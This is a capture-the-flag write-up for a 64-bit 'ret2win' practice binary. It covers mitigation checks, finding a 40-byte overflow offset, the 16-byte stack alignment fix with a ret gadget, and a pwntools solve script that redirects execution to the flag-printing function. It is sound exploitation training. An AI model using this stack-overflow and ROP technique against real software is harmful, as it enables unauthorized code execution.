# Challenge: ret2win (64-bit)

## 1. Binary Analysis

Initial diagnostics using `checksec` yielded the following mitigation properties:

* **Arch**: amd64-64-little
* **RELRO**: Partial RELRO
* **Stack**: No canary found
* **NX**: NX enabled
* **PIE**: No PIE (0x400000)
* **Stripped**: No

### Key Takeaways
1.  The absence of a stack canary allows for an arbitrary overwrite of the saved return address via a classic stack buffer overflow.
2.  `NX enabled` prevents execution of shellcode on the stack, necessitating a Return-Oriented Programming (ROP) approach.
3.  `No PIE` guarantees that the text segment addresses (including functions and gadgets) remain static across executions at the base of `0x400000`.

---

## 2. Vulnerability & Target Identification

The binary prompts for user input inside the `pwnme` function using `read()`, which permits a larger input size than the allocated stack buffer, causing a buffer overflow.

Our objective is to redirect execution flow to the `ret2win` function, which reads and outputs the content of `flag.txt`. 

Using `nm` or `gdb`, the static address of the winning function was located:
* `ret2win` entry address: `0x400000` + offset = `0x400756`

---

## 3. Offset Determination

By supplying a 100-byte unique cyclic pattern to the binary within GDB, the application encountered a Segmentation Fault (`SIGSEGV`). Inspecting the stack pointer register (`$rsp`) at the crash point revealed the overwritten sequence.

Querying the pattern location via `pwntools`:
```bash
python3 -c 'from pwn import *; print(cyclic_find(0x6161616c6161616b))'

```

The precise padding offset required to reach the saved return address was determined to be **40 bytes**.

---

## 4. Exploit & Stack Alignment (The 16-byte Alignment Trap)

Initially, jumping directly to `0x400756` resulted in an immediate `EOF` crash without displaying the flag. This behavior occurs because modern 64-bit Ubuntu GLIBC environments enforce strict 16-byte stack alignment requirements when executing SSE instructions (such as `movaps`) inside functions like `system()`.

To realign the stack pointer (`RSP`), a benign `ret` gadget (`0x40053e`) was introduced immediately preceding the `ret2win` target address. The `ret` instruction pops 8 bytes off the stack, successfully establishing the mandated 16-byte boundary alignment.

### Payload Layout

```text
+-----------------------+-----------------------+
|   Padding (40 bytes)  |  'A' * 40             |
+-----------------------+-----------------------+
|   Return Address      |  ret gadget (0x40053e)|  <- Fixed 16-byte alignment
+-----------------------+-----------------------+
|   Target Address      |  ret2win (0x400756)  |
+-----------------------+-----------------------+

```

---

## 5. Exploit Script (`solve.py`)

```python
#!/usr/bin/env python3
from pwn import *

# Context setup
elf = context.binary = ELF('./ret2win')
io = process(elf.path)

# Exploit parameters
offset = 40
ret_gadget = 0x40053e      # Alignment fixer
target_address = 0x400756  # ret2win entry

# Construct aligned payload
payload = flat(
    {offset: [p64(ret_gadget), p64(target_address)]}
)

io.sendlineafter(b'please?', payload)
io.interactive()
